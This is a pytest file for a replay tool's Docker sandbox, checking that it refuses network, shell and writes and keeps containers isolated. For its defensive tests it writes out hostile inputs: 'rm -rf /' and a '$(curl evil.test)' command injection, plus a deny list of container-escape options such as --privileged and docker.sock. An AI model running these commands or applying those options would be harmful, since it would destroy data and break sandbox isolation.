"""Sandbox policy: replay runs with no network, no writes, no shell."""

from __future__ import annotations

from pathlib import Path

import pytest

from replay.config.models import StorageConfig
from replay.replay_engine.engine import ReplayEngine
from replay.replay_engine.execution import ReplayExecutionPlan
from replay.sandbox.backend import (
    BackendAvailability,
    BackendCapabilities,
    BackendStatus,
    SandboxExecutionResult,
    UnavailableSandboxBackend,
)
from replay.sandbox.docker_backend import DockerSandboxBackend
from replay.sandbox.mounts import WorkspaceMount
from replay.sandbox.policy import SandboxPolicy
from replay.snapshots.models import (
    Snapshot,
    SnapshotFailure,
    SnapshotRequest,
    SnapshotResponse,
)
from replay.snapshots.storage import SnapshotStore

GOOD_IMAGE = "python@sha256:" + "a" * 64


class FakeDocker(DockerSandboxBackend):
    def __init__(self, available=True):
        super().__init__(image=GOOD_IMAGE)
        self.available, self.calls = available, []

    def check_availability(self):
        ok = self.available
        return BackendAvailability(
            BackendStatus.AVAILABLE if ok else BackendStatus.UNAVAILABLE,
            "fake",
            BackendCapabilities(ok, ok, ok, ok),
        )

    def execute_result(self, command, *, policy, workspace_mount=None):
        self.calls.append((command, policy, workspace_mount))
        return SandboxExecutionResult(exit_code=0)


# ---- policy ------------------------------------------------------------------


def test_default_policy_is_restrictive():
    policy = SandboxPolicy()
    assert not (
        policy.allow_network
        or policy.allow_application_writes
        or policy.allow_shell
        or policy.allow_subprocesses
    )
    policy.validate()


@pytest.mark.parametrize(
    "flag", ["allow_network", "allow_application_writes", "allow_shell", "allow_subprocesses"]
)
def test_every_unsafe_capability_is_refused(flag):
    with pytest.raises(ValueError):
        SandboxPolicy(**{flag: True}).validate()


@pytest.mark.parametrize(
    "kwargs",
    [
        {"timeout_seconds": 0},
        {"timeout_seconds": -1},
        {"max_memory_bytes": 0},
        {"max_output_bytes": 0},
    ],
)
def test_limits_must_be_positive(kwargs):
    with pytest.raises(ValueError):
        SandboxPolicy(**kwargs)


# ---- docker command line -------------------------------------------------------


@pytest.fixture
def run_args(tmp_path):
    backend = DockerSandboxBackend(image=GOOD_IMAGE)
    mount = WorkspaceMount.create(tmp_path)
    return backend._build_run_command(
        "replay-test", ("python", "-c", "print(1)"), SandboxPolicy(), mount
    )


def test_container_is_isolated(run_args):
    for required in (
        "--network=none",
        "--read-only",
        "--cap-drop=ALL",
        "--security-opt=no-new-privileges",
        "--pull=never",
        "--rm",
    ):
        assert required in run_args
    assert any(a.startswith("--pids-limit=") for a in run_args)
    assert any(a.startswith("--memory=") for a in run_args)
    assert "--user=65532:65532" in run_args


def test_container_has_no_dangerous_options(run_args):
    joined = " ".join(run_args)
    for forbidden in (
        "--privileged",
        "--cap-add",
        "--network=host",
        "--net=host",
        "--pid=host",
        "--ipc=host",
        "--userns=host",
        "docker.sock",
        "--device",
        "-v ",
        "--volume",
        "--security-opt=seccomp=unconfined",
        "--security-opt=apparmor=unconfined",
        "--add-host",
    ):
        assert forbidden not in joined, forbidden


def test_workspace_is_mounted_read_only_at_fixed_path(run_args, tmp_path):
    mounts = [a for a in run_args if a.startswith("type=bind")]
    assert len(mounts) == 1
    assert mounts[0].endswith("target=/workspace,readonly")
    assert f"source={tmp_path.resolve()}" in mounts[0]
    assert run_args.count("--mount") == 1


def test_tmp_is_noexec_and_small(run_args):
    tmpfs = run_args[run_args.index("--tmpfs") + 1]
    assert "noexec" in tmpfs and "nosuid" in tmpfs and "nodev" in tmpfs


def test_command_is_argv_after_the_image_with_no_shell(run_args):
    image_at = run_args.index(GOOD_IMAGE)
    assert run_args[image_at + 1 :] == ["python", "-c", "print(1)"]


def test_hostile_command_text_stays_one_argument(tmp_path):
    backend = DockerSandboxBackend(image=GOOD_IMAGE)
    nasty = "echo hi; rm -rf / && $(curl evil.test)"
    args = backend._build_run_command("n", ("sh", "-c", nasty), SandboxPolicy())
    assert args[-1] == nasty and args.count(nasty) == 1


@pytest.mark.parametrize(
    "image",
    [
        "python:3.12",
        "python",
        "python@sha256:abc",
        "python@sha256:" + "G" * 64,
        "evil@sha256:" + "a" * 64,
        "",
        None,
        "python@sha256:" + "a" * 64 + " --privileged",
    ],
)
def test_only_pinned_python_image_digests_are_accepted(image):
    with pytest.raises(ValueError):
        DockerSandboxBackend(image=image)


@pytest.mark.parametrize(
    "command", [(), [], ("",), ("python", ""), ("a\x00b",), "python -c x", None]
)
def test_invalid_commands_are_rejected(command):
    with pytest.raises(ValueError):
        DockerSandboxBackend._validate_command(command)


# ---- mounts --------------------------------------------------------------------


def test_mounts_must_be_read_only_existing_absolute_directories(tmp_path):
    with pytest.raises(ValueError):
        WorkspaceMount(tmp_path, read_only=False)
    with pytest.raises(ValueError):
        WorkspaceMount(tmp_path, container_path="/etc")
    with pytest.raises(ValueError):
        WorkspaceMount(Path("relative"))
    with pytest.raises(ValueError):
        WorkspaceMount(tmp_path / "missing")
    with pytest.raises(ValueError):
        WorkspaceMount.create(tmp_path / "missing")
    file = tmp_path / "f"
    file.write_text("x")
    with pytest.raises(ValueError):
        WorkspaceMount.create(file)


def test_mount_resolves_symlinks_to_the_real_directory(tmp_path):
    real = tmp_path / "real"
    real.mkdir()
    (tmp_path / "link").symlink_to(real)
    assert WorkspaceMount.create(tmp_path / "link").host_path == real.resolve()


# ---- engine --------------------------------------------------------------------


def _store_with_snapshot(tmp_path, **metadata):
    store = SnapshotStore(StorageConfig(directory=tmp_path / "s"))
    store.save(
        Snapshot(
            snapshot_id="s1",
            captured_at="2026-12-05T10:00:00+00:00",
            request=SnapshotRequest(method="GET", url="https://x.test/a"),
            response=SnapshotResponse(status_code=500),
            failure=SnapshotFailure(type="E", message="m"),
            metadata=metadata,
        )
    )
    return store


def _plan(tmp_path, command=("python", "ok.py")):
    workspace = tmp_path / "ws"
    workspace.mkdir(exist_ok=True)
    return ReplayExecutionPlan.create(snapshot_id="s1", workspace=workspace, command=command)


def test_engine_refuses_any_backend_that_is_not_the_verified_docker_one(tmp_path):
    engine = ReplayEngine(_store_with_snapshot(tmp_path), backend=UnavailableSandboxBackend())
    report = engine.execute(_plan(tmp_path))
    assert report.outcome.status.value == "blocked"
    assert report.outcome.diagnostics[0].code == "UNSUPPORTED_SANDBOX_BACKEND"


def test_engine_blocks_when_docker_is_unavailable(tmp_path):
    backend = FakeDocker(available=False)
    engine = ReplayEngine(_store_with_snapshot(tmp_path), backend=backend)
    report = engine.execute(_plan(tmp_path))
    assert report.outcome.status.value == "blocked"
    assert backend.calls == []


def test_engine_blocks_a_policy_that_asks_for_network(tmp_path):
    backend = FakeDocker()
    engine = ReplayEngine(
        _store_with_snapshot(tmp_path), backend=backend, policy=SandboxPolicy(allow_network=True)
    )
    report = engine.execute(_plan(tmp_path))
    assert report.outcome.status.value == "blocked"
    assert backend.calls == []


def test_command_comes_only_from_the_caller_never_from_the_snapshot(tmp_path):
    store = _store_with_snapshot(tmp_path, command=["rm", "-rf", "/"], workspace="/", image="evil")
    backend = FakeDocker()
    engine = ReplayEngine(store, backend=backend)
    engine.execute(_plan(tmp_path, command=("python", "ok.py")))

    ((command, policy, mount),) = backend.calls
    assert command == ("python", "ok.py")
    assert mount.host_path == (tmp_path / "ws").resolve()
    assert mount.read_only is True
    assert policy.allow_network is False


def test_unknown_snapshot_never_reaches_the_sandbox(tmp_path):
    backend = FakeDocker()
    engine = ReplayEngine(_store_with_snapshot(tmp_path), backend=backend)
    plan = ReplayExecutionPlan.create(
        snapshot_id="missing", workspace=tmp_path, command=("python", "x.py")
    )
    assert engine.execute(plan).outcome.status.value == "blocked"
    assert backend.calls == []
